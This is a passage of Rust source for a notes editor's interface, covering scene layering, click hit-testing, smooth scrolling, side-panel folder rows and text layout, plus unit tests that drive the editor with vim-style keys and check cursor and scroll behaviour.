        let (top, clip) = text_of(&self.pane);
        let mut base = vec![
            TextBlock {
                buffer: &self.pane.body,
                x: self.pane.body_left,
                y: top,
                clip,
                color: self.theme.text,
            },
            TextBlock {
                buffer: &self.status_left,
                x: small_left,
                y: self.status_text_y,
                clip: [
                    0.0,
                    self.status_text_y,
                    self.status_right_x - 8.0 * self.scale,
                    self.height,
                ],
                color: self.theme.status_text,
            },
            TextBlock {
                buffer: &self.status_right,
                x: self.status_right_x,
                y: self.status_text_y,
                clip: [0.0, self.status_text_y, self.width, self.height],
                color: self.theme.status_text,
            },
        ];
        if let Some((buffer, placed)) = &self.pane.cursor_glyph {
            base.push(TextBlock {
                buffer,
                x: placed.x,
                y: placed.y,
                clip: placed.clip,
                color: self.theme.text,
            });
        }
        if self.tab_bar_height > 0.0 {
            base.push(TextBlock {
                buffer: &self.tabs,
                x: self.tabs_x,
                y: ((self.tab_bar_height - self.small_line_px()) / 2.0).round(),
                clip: [0.0, 0.0, self.tabs_right, self.tab_bar_height],
                color: self.theme.dim,
            });
        }
        if self.side_width > 0.0 {
            let inner = (12.0 * self.scale).round();
            let right = self.side_width - 6.0 * self.scale;
            let bottom = self.status_text_y - 6.0 * self.scale;
            base.push(TextBlock {
                buffer: &self.side_tools,
                x: inner,
                y: (self.tab_bar_height + inner * 0.8).round(),
                clip: [0.0, self.tab_bar_height, right, self.side_list_top],
                color: self.theme.text,
            });
            base.push(TextBlock {
                buffer: &self.side,
                x: inner,
                y: self.side_list_top - self.side_scroll,
                clip: [0.0, self.side_list_top, right, bottom],
                color: self.theme.text,
            });
        }
        let placed = |texts| placed_text(texts, self.theme.text);
        if let Some(other) = &self.other {
            let (top, clip) = text_of(other);
            base.push(TextBlock {
                buffer: &other.body,
                x: other.body_left,
                y: top,
                clip,
                color: self.theme.text,
            });
        }
        // Line numbers go where the text is now, which the side panel and
        // the width of the window move: and nowhere, while something else
        // has all of the note's room.
        for pane in [Some(&self.pane), self.other.as_ref()]
            .into_iter()
            .flatten()
        {
            let (top, clip) = text_of(pane);
            let beside = [clip[0], clip[1], pane.body_left.min(clip[2]), clip[3]];
            base.extend(pane.gutter.iter().map(|(buffer, left_of, down)| TextBlock {
                buffer,
                x: pane.body_left - left_of,
                y: top + down,
                clip: beside,
                color: self.theme.dim,
            }));
        }
        base.extend(placed(&self.agent_text));
        if let Some(said) = self.agent_said.as_ref().filter(|_| self.agent_width > 0.0) {
            base.push(TextBlock {
                buffer: &said.buffer,
                x: said.placed.x,
                y: said.placed.y,
                clip: said.placed.clip,
                color: self.theme.text,
            });
        }
        base.extend(self.terminal_text());
        for pane in [Some(&self.pane), self.other.as_ref()]
            .into_iter()
            .flatten()
        {
            if let Some(Room {
                message: Some((buffer, placed)),
                ..
            }) = &pane.room
            {
                base.push(TextBlock {
                    buffer,
                    x: placed.x,
                    y: placed.y,
                    clip: placed.clip,
                    color: self.theme.warning,
                });
            }
        }
        Scene {
            background: self.theme.background,
            layers: vec![
                Layer {
                    quads: &self.quads,
                    rounds: &self.rounds,
                    images: &self.images,
                    texts: base,
                },
                Layer {
                    quads: &[],
                    rounds: &[],
                    images: &self.chrome_images,
                    texts: Vec::new(),
                },
                Layer {
                    quads: &self.float_quads,
                    rounds: &self.float_rounds,
                    images: &self.float_images,
                    texts: placed(&self.float_text),
                },
                Layer {
                    quads: &self.overlay_quads,
                    rounds: &self.overlay_rounds,
                    images: &self.overlay_images,
                    texts: placed(&self.overlay_text),
                },
                // (What is being composed is over everything: it is where
                // the typing is, whatever that is in.)
                Layer {
                    quads: &self.ime_quads,
                    rounds: &[],
                    images: &[],
                    texts: placed(&self.ime_text),
                },
            ],
        }
    }

    /// What is under a point in the window, if anything that can be clicked.
    pub fn hit(&self, x: f32, y: f32, rope: &Rope) -> Option<Target> {
        let within = |rect: &Rect| x >= rect[0] && x < rect[2] && y >= rect[1] && y < rect[3];
        let topmost = |targets: &[(Rect, Target)]| {
            let found = targets.iter().rev().find(|(rect, _)| within(rect));
            found.map(|(_, target)| target.clone())
        };
        // The window's own buttons are over everything.
        if let Some(target) = topmost(&self.window_targets) {
            return Some(target);
        }
        // The bar across the top, where the window draws it, is what the
        // window is moved by, wherever nothing else is on it.
        let on_bar = self.title_bar.is_some_and(|bar| within(&bar));
        let bar = on_bar.then_some(Target::Window(Frame::Drag));
        // A menu or list that is up is over everything else.
        if let Some(frame) = &self.overlay_frame {
            let over = topmost(&self.overlay_targets).or(within(frame).then_some(Target::Inside));
            if over.is_some() {
                return over;
            }
            // And has every click while it is up; the page of settings
            // leaves what is around it to be clicked.
            if self.overlay_modal {
                return bar;
            }
        }
        if let Some(target) = topmost(&self.chrome_targets) {
            return Some(target);
        }
        if bar.is_some() || self.overlay_frame.is_some() {
            return bar;
        }
        if x < self.side_width {
            return None;
        }
        // A page of a Typst note's preview is clicked to go to where what
        // is on it there was written.
        if let Some(place) = self.page_at(x, y) {
            return Some(place);
        }
        if y < self.body_top || y > self.body_top + self.body_height || self.over_preview(x) {
            return None;
        }
        // The pane that has not got the keys: a click there gives it them,
        // and what is under the pointer is found when it has them.
        if self.over_other(x) {
            return Some(Target::OtherPane);
        }
        if x < self.pane.left || x >= self.pane.right {
            return None;
        }
        let cursor = self
            .pane
            .body
            .hit(x - self.pane.body_left, y - self.text_top())?;
        // A click on a row that is not a line of the note (the room under a
        // piece, what code printed) is a click on the line it is under.
        let row = self.line_row(cursor.line)?;
        let cursor = if row == cursor.line {
            cursor
        } else {
            Cursor::new(row, 0)
        };
        let line = self.line_of(row)?.min(rope.len_lines() - 1);
        let (start, end) = (line_start(rope, line), line_end(rope, line));
        let shown = self.pane.lines.get(row)?;
        if shown
            .checkbox
            .as_ref()
            .is_some_and(|bytes| bytes.contains(&cursor.index) || bytes.end == cursor.index)
        {
            return Some(Target::Checkbox(start));
        }
        // From the character shown there, back to the one in the source.
        let display_column = shown
            .text
            .char_indices()
            .take_while(|(byte, _)| *byte < cursor.index)
            .count();
        Some(Target::Text(
            (start + shown.source_column(display_column)).min(end),
        ))
    }

    /// The place in the note's text nearest a point in the window, for a
    /// selection being dragged: a point outside the text counts as on its
    /// nearest edge.
    pub fn hit_text(&self, x: f32, y: f32, rope: &Rope) -> Option<usize> {
        let x = x.clamp(
            self.pane.body_left,
            self.pane.body_left + self.pane.text_width,
        );
        let y = y.clamp(self.body_top + 1.0, self.body_top + self.body_height - 1.0);
        if let Some(cursor) = self
            .pane
            .body
            .hit(x - self.pane.body_left, y - self.text_top())
        {
            let row = self.line_row(cursor.line)?;
            let line = self.line_of(row)?.min(rope.len_lines() - 1);
            let shown = self.pane.lines.get(row)?;
            let column = match row == cursor.line {
                true => shown
                    .text
                    .char_indices()
                    .take_while(|(byte, _)| *byte < cursor.index)
                    .count(),
                false => usize::MAX,
            };
            let (start, end) = (line_start(rope, line), line_end(rope, line));
            return Some(
                start
                    .saturating_add(shown.source_column(column.min(shown.text.chars().count())))
                    .min(end),
            );
        }
        // Below the last line: the end of what is shown.
        let last = self.line_row(self.pane.lines.len().checked_sub(1)?)?;
        let last = self.line_of(last)?.min(rope.len_lines() - 1);
        Some(line_end(rope, last))
    }

    /// Scroll by so many lines of text, as the wheel does, taking the
    /// cursor along if it would leave the screen. Where the view glides it
    /// gets there over the frames that follow; otherwise it is there now.
    #[cfg(test)]
    fn scroll_lines(&mut self, fonts: &mut FontSystem, view: &mut View<'_>, delta: isize) {
        self.scroll_by(fonts, view, delta as f32);
    }

    /// Scroll by so many lines of text, or any part of one (which is what a
    /// touchpad asks for), taking the cursor along if it would leave the
    /// screen. Where the view glides it gets there over the frames that
    /// follow; otherwise it is there now.
    pub fn scroll_by(&mut self, fonts: &mut FontSystem, view: &mut View<'_>, lines: f32) {
        self.wheel_turned(fonts, view, lines, true);
    }

    /// Whether a point across the window is over the pane that has not got
    /// the keys, where there are two panes.
    pub fn over_other(&self, x: f32) -> bool {
        let over = |pane: &Pane| x >= pane.left && x < pane.right;
        self.other.as_ref().is_some_and(over)
    }

    /// Scroll the pane that has not got the keys, as [`Ui::scroll_by`]
    /// scrolls the one that has: the wheel moves the pane it is over, and
    /// the keys stay where they are.
    pub fn scroll_other(&mut self, fonts: &mut FontSystem, view: &mut View<'_>, lines: f32) {
        self.wheel_turned(fonts, view, lines, false);
    }

    fn wheel_turned(
        &mut self,
        fonts: &mut FontSystem,
        view: &mut View<'_>,
        lines: f32,
        keys: bool,
    ) {
        let (line_px, tall) = (self.line_px(), self.body_height);
        let glides = self.animated && view.smooth;
        let pane = match keys {
            true => &mut self.pane,
            false => match self.other.as_mut() {
                Some(other) => other,
                None => return,
            },
        };
        pane.wheel += lines * line_px;
        if glides {
            // Not so far ahead that it goes on long after the wheel stops.
            let most = 3.0 * tall.max(line_px);
            pane.wheel = pane.wheel.clamp(-most, most);
            self.gliding = true;
        } else {
            self.layout(fonts, view);
        }
    }
}

/// A note as a pane is to show it: what the workspace says of the note,
/// and of the pane.
#[derive(Clone, Copy)]
struct Showing<'a> {
    path: &'a str,
    typst_math: bool,
    others: &'a [(usize, usize)],
    problems: &'a [Problem],
    outputs: (&'a [Output], u64),
    /// Whether this is the pane that has the keys.
    keys: bool,
    /// For a pane that has not: the line and column at which text is being
    /// typed into its note, from the pane that has.
    typing: Option<(usize, usize)>,
    /// Which pane it is: the left one or the only one, or the right one.
    side: usize,
}

/// What every pane of a frame is laid out with.
#[derive(Clone, Copy)]
struct Shared<'a> {
    rendered: bool,
    smooth: bool,
    spelling: Option<&'a Speller>,
    completion: Option<&'a Completion>,
    /// Whether a menu or a list is up over the note.
    covered: bool,
    /// Whether the keys are somewhere other than the note: with an agent,
    /// or in the terminal.
    elsewhere: bool,
    /// How long it has been since the last frame.
    moment: f32,
    /// How much of the foot of the window is not the note's: the status
    /// line, and the terminal's pane where there is one.
    below: f32,
}

/// What the note's text is laid out from, besides the text itself: handed
/// about by what moves the view.
#[derive(Clone, Copy)]
struct Shown<'a> {
    /// How many lines of text fit down the window.
    rows: usize,
    path: &'a str,
    rendered: bool,
    outputs: (&'a [Output], u64),
}

/// How long the view takes to cover most of the way to where it is going,
/// in seconds.
const GLIDE: f32 = 0.055;

/// How far to go in this frame towards somewhere `left` pixels off: a part
/// of what is left that grows with how long the frame took, in whole pixels
/// so that text stays sharp, and never less than one, so that it arrives.
fn ease(left: f32, moment: f32) -> f32 {
    let step = (left * (1.0 - (-moment / GLIDE).exp())).round();
    match step.abs() < 1.0 {
        true => left.signum() * left.abs().min(1.0),
        false => step,
    }
}

/// How many lines a note has, as a reader would count them: the empty line
/// after a final line break is not one.
fn written_lines(rope: &Rope) -> usize {
    let (lines, chars) = (rope.len_lines(), rope.len_chars());
    let ends_broken = chars > 0 && rope.char(chars - 1) == '\n';
    if ends_broken { lines - 1 } else { lines }
}

/// The row made under a piece being edited: nothing of the note's is on it.
fn room_line() -> markdown::Line {
    markdown::Line {
        text: " ".to_owned(),
        spans: Vec::new(),
        kind: LineKind::Collapsed,
        map: Some(vec![0]),
        code: Vec::new(),
        labels: Vec::new(),
        struck: Vec::new(),
        checkbox: None,
        embeds: Vec::new(),
    }
}

/// A line of what code printed, shown under the code without being a line
/// of the note.
fn printed_line(text: String) -> markdown::Line {
    let style = markdown::Style {
        tone: Tone::Quote,
        bold: false,
        italic: false,
    };
    markdown::Line {
        spans: vec![markdown::Span {
            range: 0..text.len(),
            style,
        }],
        text,
        kind: LineKind::Printed,
        map: None,
        code: Vec::new(),
        labels: Vec::new(),
        struck: Vec::new(),
        checkbox: None,
        embeds: Vec::new(),
    }
}

/// A row for a picture that code made, shown in the same way.
fn picture_line(piece: Typeset) -> markdown::Line {
    markdown::Line {
        kind: LineKind::Picture { collapsed: 0 },
        embeds: vec![markdown::Embed {
            piece,
            source: 0..0,
            shown: Some(0..1),
        }],
        ..room_line()
    }
}

/// The rows of the side panel for what is in a folder: the folders in it,
/// each followed by what is in it unless it is closed up, and then its
/// notes.
fn folder_rows(
    panel: &Panel,
    folder: &str,
    depth: usize,
    showing: &str,
    theme: &Theme,
    rows: &mut Vec<SideRow>,
) {
    let indent = "  ".repeat(depth);
    for inner in folders::children(&panel.folders, folder) {
        let closed = panel.folded.iter().any(|folded| folded == inner);
        // Closed up, it says how much is in it.
        // A folder is a picture of one, open or shut, where there are
        // pictures; and an arrow that points along or down where not.
        let (shut, open) = match icon_font() {
            Some(_) => (iconed(Icon::Folder), iconed(Icon::FolderOpen)),
            None => ("\u{25b8} ".to_owned(), "\u{25be} ".to_owned()),
        };
        let text = if closed {
            let notes = panel.notes.iter();
            let count = notes.filter(|note| note.path.is_at_or_under(inner)).count();
            format!("{indent}{shut}{}  {count}", folders::name(inner))
        } else {
            format!("{indent}{open}{}", folders::name(inner))
        };
        rows.push(SideRow::Item {
            text,
            color: theme.status_text,
            target: Some(Target::Folder(inner.to_owned())),
            current: false,
            chip: None,
        });
        if !closed {
            folder_rows(panel, inner, depth + 1, showing, theme, rows);
        }
    }
    for note in panel
        .notes
        .iter()
        .filter(|note| note.path.parent() == folder)
    {
        rows.push(SideRow::Item {
            text: format!("{indent}{}{}", iconed(Icon::Note), note.path.stem()),
            color: theme.text,
            target: Some(Target::Note(note.path.to_string())),
            current: note.path.as_str() == showing,
            chip: None,
        });
    }
}

/// Text that was laid out along with where it goes, ready to draw.
fn placed_text(texts: &[(Buffer, Placed)], color: Rgba) -> Vec<TextBlock<'_>> {
    let mut blocks = Vec::with_capacity(texts.len());
    for (buffer, placed) in texts {
        blocks.push(TextBlock {
            buffer,
            x: placed.x,
            y: placed.y,
            clip: placed.clip,
            color,
        });
    }
    blocks
}

/// Where a box overlay put itself, for what goes inside it.
struct BoxFrame {
    left: f32,
    width: f32,
    inner: f32,
    row: f32,
    text_left: f32,
    clip: [f32; 4],
    content_top: f32,
    metrics: Metrics,
}

#[derive(Clone, Copy)]
struct Caret {
    x: f32,
    top: f32,
    height: f32,
    /// Where the baseline of the row's text is, down from the top of the
    /// text.
    baseline: f32,
    /// Width of the character under the cursor, if there is one.
    glyph_width: Option<f32>,
}

fn to_color(c: Rgba) -> glyphon::Color {
    glyphon::Color::rgba(c.0, c.1, c.2, c.3)
}

/// What is said where a Typst package is waited for.
fn fetching(package: &str) -> String {
    format!("Fetching {package}\u{2026}")
}

/// A line of a Typst note: shown as written, with headings picked out.
fn typst_line(source: &str) -> markdown::Line {
    let level = source.chars().take_while(|&c| c == '=').count();
    let heading = (1..=6).contains(&level) && source[level..].starts_with(' ');
    let style = markdown::Style {
        tone: if heading { Tone::Heading } else { Tone::Text },
        bold: heading,
        italic: false,
    };
    markdown::Line {
        text: source.to_owned(),
        spans: vec![markdown::Span {
            range: 0..source.len(),
            style,
        }],
        kind: if heading {
            LineKind::Heading(level as u8)
        } else {
            LineKind::Text
        },
        map: None,
        code: Vec::new(),
        labels: Vec::new(),
        struck: Vec::new(),
        checkbox: None,
        embeds: Vec::new(),
    }
}

/// One line of text with coloured stretches. Later spans paint over earlier
/// ones.
fn styled_line(text: String, attrs: &Attrs, spans: &[(Range<usize>, Rgba)]) -> BufferLine {
    let mut styles = AttrsList::new(attrs);
    for (range, color) in spans {
        if range.start < range.end && range.end <= text.len() {
            styles.add_span(range.clone(), &attrs.clone().color(to_color(*color)));
        }
    }
    BufferLine::new(text, LineEnding::Lf, styles, Shaping::Advanced)
}

/// Have the pictures in a line drawn as pictures. A picture is a character
/// of the typeface of pictures, whatever the text round it is set in: left
/// to itself it would be looked for in any typeface that has something at
/// that place, and found wrong. And it is set half as large again as the
/// text, which is two cells wide: one the size of a letter is hard to make
/// out.
fn pictures_in(line: &mut BufferLine, family: &'static str, metrics: Metrics) {
    let places: Vec<(usize, usize)> = (line.text().char_indices())
        .filter(|(_, c)| is_icon(*c))
        .map(|(at, c)| (at, c.len_utf8()))
        .collect();
    if places.is_empty() {
        return;
    }
    let mut styles = line.attrs_list().clone();
    let larger = Metrics::new(metrics.font_size * 1.5, metrics.line_height);
    for (at, len) in places {
        let as_it_is = AttrsOwned::new(&styles.get_span(at));
        let picture = as_it_is
            .as_attrs()
            .family(Family::Name(family))
            .metrics(larger);
        styles.add_span(at..at + len, &picture);
    }
    line.set_attrs_list(styles);
}

/// Replace a buffer's lines and lay them out.
///
/// Replacing the lines directly does not mark the buffer as needing layout,
/// so any change of size or metrics is settled on an empty buffer first, and
/// then each new line is laid out explicitly.
///
/// This is for the interface, which is set on a grid: every character a
/// whole number of pixels wide, and one that comes from another typeface (a
/// picture, a letter this one lacks) made to fit a cell or two.
fn set_lines(
    buffer: &mut Buffer,
    fonts: &mut FontSystem,
    metrics: Metrics,
    width: Option<f32>,
    wrap: Wrap,
    mut lines: Vec<BufferLine>,
) {
    let cell = (ADVANCE_EM * metrics.font_size).round().max(1.0);
    buffer.set_monospace_width(Some(cell));
    if let Some(family) = icon_font() {
        for line in &mut lines {
            pictures_in(line, family, metrics);
        }
    }
    lay_lines(buffer, fonts, metrics, width, wrap, lines);
}

/// The same for a note's text, which is in whatever typeface was chosen
/// for it, and in more than one size.
fn set_body_lines(
    buffer: &mut Buffer,
    fonts: &mut FontSystem,
    metrics: Metrics,
    width: Option<f32>,
    wrap: Wrap,
    lines: Vec<BufferLine>,
) {
    buffer.set_monospace_width(None);
    lay_lines(buffer, fonts, metrics, width, wrap, lines);
}

fn lay_lines(
    buffer: &mut Buffer,
    fonts: &mut FontSystem,
    metrics: Metrics,
    width: Option<f32>,
    wrap: Wrap,
    lines: Vec<BufferLine>,
) {
    // Letters start on whole pixels: between them they look soft.
    buffer.set_hinting(Hinting::Enabled);
    buffer.lines.clear();
    buffer.set_metrics(metrics);
    buffer.set_wrap(wrap);
    buffer.set_tab_width(4);
    buffer.set_size(width, None);
    buffer.shape_until_scroll(fonts, false);
    buffer.lines = lines;
    for line in 0..buffer.lines.len() {
        buffer.line_layout(fonts, line);
    }
    buffer.set_redraw(true);
}

/// Where a stretch of a one-line buffer falls: its left edge and width.
fn span_extent(buffer: &Buffer, bytes: Range<usize>) -> Option<(f32, f32)> {
    let run = buffer.layout_runs().next()?;
    let mut glyphs = run
        .glyphs
        .iter()
        .filter(|g| g.start >= bytes.start && g.end <= bytes.end);
    let first = glyphs.next()?;
    let (left, right) = glyphs.fold((first.x, first.x + first.w), |(l, r), g| {
        (l.min(g.x), r.max(g.x + g.w))
    });
    Some((left, right - left))
}

/// Where a place in a line that has been laid out is: how far across, and
/// how far down the top of the row it is on. (The line may be on several
/// rows; the end of it is the end of the last.)
fn place_in(buffer: &Buffer, byte: usize) -> Option<(f32, f32)> {
    let mut end = None;
    for run in buffer.layout_runs() {
        if let Some(glyph) = run.glyphs.iter().find(|glyph| glyph.start >= byte) {
            return Some((glyph.x, run.line_top));
        }
        end = Some((run.line_w, run.line_top));
    }
    end
}

/// Byte offset of a character position in a string.
fn char_to_byte(text: &str, chars: usize) -> usize {
    text.char_indices()
        .nth(chars)
        .map_or(text.len(), |(byte, _)| byte)
}

/// Byte offset within a line of a column given in characters.
fn byte_offset(rope: &Rope, line: usize, col: usize) -> usize {
    let start = line_start(rope, line);
    let end = (start + col).min(line_end(rope, line));
    rope.slice(start..end).len_bytes()
}

#[cfg(test)]
mod tests {
    use std::sync::Arc;

    use folio_core::NoteDoc;

    use super::*;

    static NO_OVERLAY: Overlay = Overlay::None;

    /// Only the bundled face, so layout is the same on every machine.
    fn fonts() -> FontSystem {
        let mut db = glyphon::fontdb::Database::new();
        for face in betamax_fonts::ALL {
            db.load_font_data(face.to_vec());
        }
        FontSystem::new_with_locale_and_db("en-US".to_owned(), db)
    }

    fn editor_with(text: &str) -> Editor {
        Editor::new(
            Arc::new(NoteDoc::with_text(text, "test")),
            "test",
            Keymap::Modal,
        )
    }

    /// Sixty lines; every fifth is long enough to wrap in a narrow window.
    fn editor() -> Editor {
        let text: Vec<String> = (1..=60)
            .map(|i| {
                if i % 5 == 0 {
                    format!("line {i} ") + &"wraps around the edge of the column ".repeat(6)
                } else {
                    format!("line {i} has some words in it")
                }
            })
            .collect();
        editor_with(&text.join("\n"))
    }

    fn view<'a>(editor: &'a mut Editor, scroll_top: &'a mut usize, rendered: bool) -> View<'a> {
        View {
            tabs: vec!["a".to_owned()],
            active: 0,
            path: "a.md",
            editor,
            scroll_top,
            labels: &[],
            outline: &[],
            overlay: &NO_OVERLAY,
            panel: None,
            rendered,
            typst_math: false,
            preview: true,
            numbers: Numbers::Off,
            running: None,
            spelling: None,
            completion: None,
            agent: None,
            terminal: None,
            theme: Box::leak(Box::default()),
            others: Vec::new(),
            problems: &[],
            problem: None,
            outputs: &[],
            outputs_version: 0,
            in_output: false,
            font: "",
            font_size: 15.0,
            connected: true,
            smooth: true,
            other: None,
        }
    }

    /// A window's worth of layout, with a renderer of its own.
    fn window(fonts: &mut FontSystem, width: u32, height: u32, scale: f32) -> Ui {
        Ui::new(fonts, Renderer::new(None, || {}), width, height, scale)
    }

    /// The point in the window where the cursor is drawn.
    fn cursor_point(ui: &Ui, editor: &Editor) -> (f32, f32) {
        let (line, col) = editor.line_col();
        let byte = byte_offset(editor.rope(), line, col);
        let caret = ui
            .caret(line - ui.pane.top_line, byte)
            .expect("cursor is on screen");
        (
            ui.pane.body_left + caret.x + 1.0,
            ui.text_top() + caret.top + caret.height / 2.0,
        )
    }

    #[test]
    fn a_click_lands_on_the_character_under_it() {
        let mut fonts = fonts();
        let mut editor = editor();
        let mut top = 0;
        let mut ui = window(&mut fonts, 700, 480, 1.0);

        // Scrolled, on wrapped lines, at line ends, and at 2x scale.
        for (keys, scale) in [
            ("", 1.0),
            ("32G", 1.0),
            ("w", 1.0),
            ("$", 1.0),
            ("3k0", 1.0),
            ("35G$", 2.0),
            ("b", 2.0),
        ] {
            ui.resize(700, 480, scale);
            editor.feed(keys);
            ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
            let (x, y) = cursor_point(&ui, &editor);
            assert_eq!(
                ui.hit(x, y, editor.rope()),
                Some(Target::Text(editor.cursor())),
                "after {keys:?} at {scale}x"
            );
        }
        assert!(top > 0, "the test must have scrolled");

        // Outside the text area is not a click on the text.
        assert_eq!(ui.hit(10.0, 479.0, editor.rope()), None);
    }

    #[test]
    fn the_cursor_is_always_laid_out_on_screen() {
        let mut fonts = fonts();
        let mut editor = editor();
        let mut top = 0;
        let mut ui = window(&mut fonts, 520, 400, 1.0);

        for keys in [
            "G",
            "gg",
            "30G",
            "10j",
            "40k",
            "G$",
            "ggVG",
            "<Esc>:25<CR>",
            "/line 4<CR>",
            "nnn",
        ] {
            editor.feed(keys);
            ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
            let (_, y) = cursor_point(&ui, &editor);
            assert!(
                y > ui.body_top && y < ui.body_top + ui.body_height,
                "after {keys:?}: cursor at y={y}"
            );
        }
    }

    #[test]
    fn scrolling_takes_the_cursor_along_and_stays_scrolled() {
        let mut fonts = fonts();
        let mut editor = editor();
        let mut top = 0;
        let mut ui = window(&mut fonts, 520, 400, 1.0);
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert_eq!((top, editor.line_col().0), (0, 0));

        // The wheel moves the view by so much text, not by so many lines of
        // the note: a line that wraps is several rows to go past.
        ui.scroll_lines(&mut fonts, &mut view(&mut editor, &mut top, true), 12);
        let after = top;
        assert!((4..12).contains(&after), "top is {after}");
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert_eq!(top, after, "and stays there");
        assert!(
            (after..after + 3).contains(&editor.line_col().0),
            "the cursor moved down to stay visible"
        );
        let (_, y) = cursor_point(&ui, &editor);
        assert!(y > ui.body_top && y < ui.body_top + ui.body_height);

        // Scrolling back up past the cursor pulls it up with the view, and
        // the layout that follows does not undo the scroll.
        editor.feed("8j");
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        ui.scroll_lines(&mut fonts, &mut view(&mut editor, &mut top, true), -40);
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert_eq!((top, ui.pane.lift), (0, 0.0));
        assert!(editor.line_col().0 < 20, "the cursor came up with the view");

        // Scrolling never goes past either end.
        ui.scroll_lines(&mut fonts, &mut view(&mut editor, &mut top, true), -5);
        assert_eq!(top, 0);
        ui.scroll_lines(&mut fonts, &mut view(&mut editor, &mut top, true), 1000);
        assert_eq!((top, ui.pane.lift), (59, 0.0));
    }

    #[test]
    fn the_view_moves_only_as_far_as_the_cursor_needs() {
        let mut fonts = fonts();
        let mut editor = editor();
        let mut top = 0;
        let mut ui = window(&mut fonts, 520, 400, 1.0);
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));

        // Going down a line at a time, the cursor's row comes to rest at
        // the foot of the window: the view has moved by what was needed,
        // which is seldom a whole number of the lines above.
        let mut partly = false;
        for _ in 0..30 {
            editor.feed("j");
            ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
            let (line, col) = editor.line_col();
            let byte = byte_offset(editor.rope(), line, col);
            let caret = ui.caret(ui.row_of(line).unwrap(), byte).unwrap();
            let foot = caret.top + caret.height - ui.pane.lift;
            assert!(foot <= ui.body_height + 0.5, "line {line}: {foot}");
            if top > 0 {
                assert!(
                    foot > ui.body_height - ui.line_px(),
                    "line {line}: the view went further than it had to"
                );
            }
            partly |= ui.pane.lift > 0.0;
        }
        assert!(top > 0 && partly, "a line was left partly in view");

        // And back up: the cursor's row at the top, no higher.
        for _ in 0..30 {
            editor.feed("k");
            ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
            let (line, col) = editor.line_col();
            let byte = byte_offset(editor.rope(), line, col);
            let caret = ui.caret(ui.row_of(line).unwrap(), byte).unwrap();
            assert!(caret.top >= ui.pane.lift - 0.5, "line {line}");
        }
        assert_eq!((top, ui.pane.lift), (0, 0.0));
    }

    #[test]
    fn a_window_glides_to_where_the_view_is_going() {
        let mut fonts = fonts();
        let mut editor = editor();
        let mut top = 0;
        let mut ui = window(&mut fonts, 520, 400, 1.0);
        ui.set_animated(true);
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert!(!ui.is_gliding());

        // Where the view is, in pixels, as far as these lines can say.
        let frames = |ui: &mut Ui, fonts: &mut FontSystem, editor: &mut Editor, top: &mut usize| {
            let mut places = Vec::new();
            for _ in 0..4000 {
                ui.layout(fonts, &mut view(editor, top, true));
                places.push((*top, ui.pane.lift));
                if !ui.is_gliding() {
                    break;
                }
            }
            places
        };

        // The wheel: there over several frames, each no further back than
        // the one before, and the cursor kept in view.
        ui.scroll_lines(&mut fonts, &mut view(&mut editor, &mut top, true), 9);
        assert!(ui.is_gliding() && top == 0, "nothing has moved yet");
        let places = frames(&mut ui, &mut fonts, &mut editor, &mut top);
        assert!(places.len() > 3, "it took {} frames", places.len());
        assert!(places.windows(2).all(|pair| pair[0] <= pair[1]));
        assert!(!ui.is_gliding() && top > 2);
        let (_, y) = cursor_point(&ui, &editor);
        assert!(y > ui.body_top && y < ui.body_top + ui.body_height);
        let rested = (top, ui.pane.lift);

        // A cursor that goes a little way out of view is followed the same
        // way; one that goes far is gone to at once.
        editor.feed("12j");
        let places = frames(&mut ui, &mut fonts, &mut editor, &mut top);
        assert!(places.len() > 3 && places[0] > rested);
        let (_, y) = cursor_point(&ui, &editor);
        assert!(y > ui.body_top && y < ui.body_top + ui.body_height);
        editor.feed("G");
        let places = frames(&mut ui, &mut fonts, &mut editor, &mut top);
        assert_eq!(places.len(), 1, "gone to at once");
        editor.feed("gg");
        let places = frames(&mut ui, &mut fonts, &mut editor, &mut top);
        assert_eq!(places, [(0, 0.0)]);

        // Where the settings say not to, it is there in one frame.
        editor.feed("G");
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        let mut jumps = view(&mut editor, &mut top, true);
        jumps.smooth = false;
        ui.scroll_lines(&mut fonts, &mut jumps, -6);
        assert!(!ui.is_gliding());
    }

    #[test]
    fn view_commands_move_the_view_around_the_cursor() {
        let mut fonts = fonts();
        let mut editor = editor();
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 400, 1.0);
        editor.feed("30G");
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));

        ui.scroll(Scroll::Top);
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert_eq!(top, 29, "zt puts the cursor's line first");

        ui.scroll(Scroll::Center);
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert!(
            (20..29).contains(&top),
            "zz puts it mid-screen, got top={top}"
        );

        ui.scroll(Scroll::Lines(3));
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert!((23..32).contains(&top));
        assert_eq!(
            editor.line_col().0,
            29,
            "Ctrl-E leaves the cursor where it is while it stays visible"
        );
    }

    #[test]
    fn rendered_lines_hide_their_markup_except_where_the_cursor_is() {
        let mut fonts = fonts();
        let mut editor = editor_with("# Title\n\nsome **bold** text\n- [ ] a task\n- [x] done\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 400, 1.0);
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));

        let shown: Vec<&str> = ui
            .pane
            .lines
            .iter()
            .map(|line| line.text.as_str())
            .collect();
        assert_eq!(shown[0], "# Title", "the cursor's line is shown as source");
        assert_eq!(shown[2], "some bold text");
        assert_eq!(shown[3], "   a task");

        // Moving the cursor there turns that line back into source.
        editor.feed("2j");
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        let shown: Vec<&str> = ui
            .pane
            .lines
            .iter()
            .map(|line| line.text.as_str())
            .collect();
        assert_eq!((shown[0], shown[2]), ("Title", "some **bold** text"));

        // With rendering off, everything is source.
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, false));
        assert!(ui.pane.lines.iter().all(|line| line.map.is_none()));
    }

    #[test]
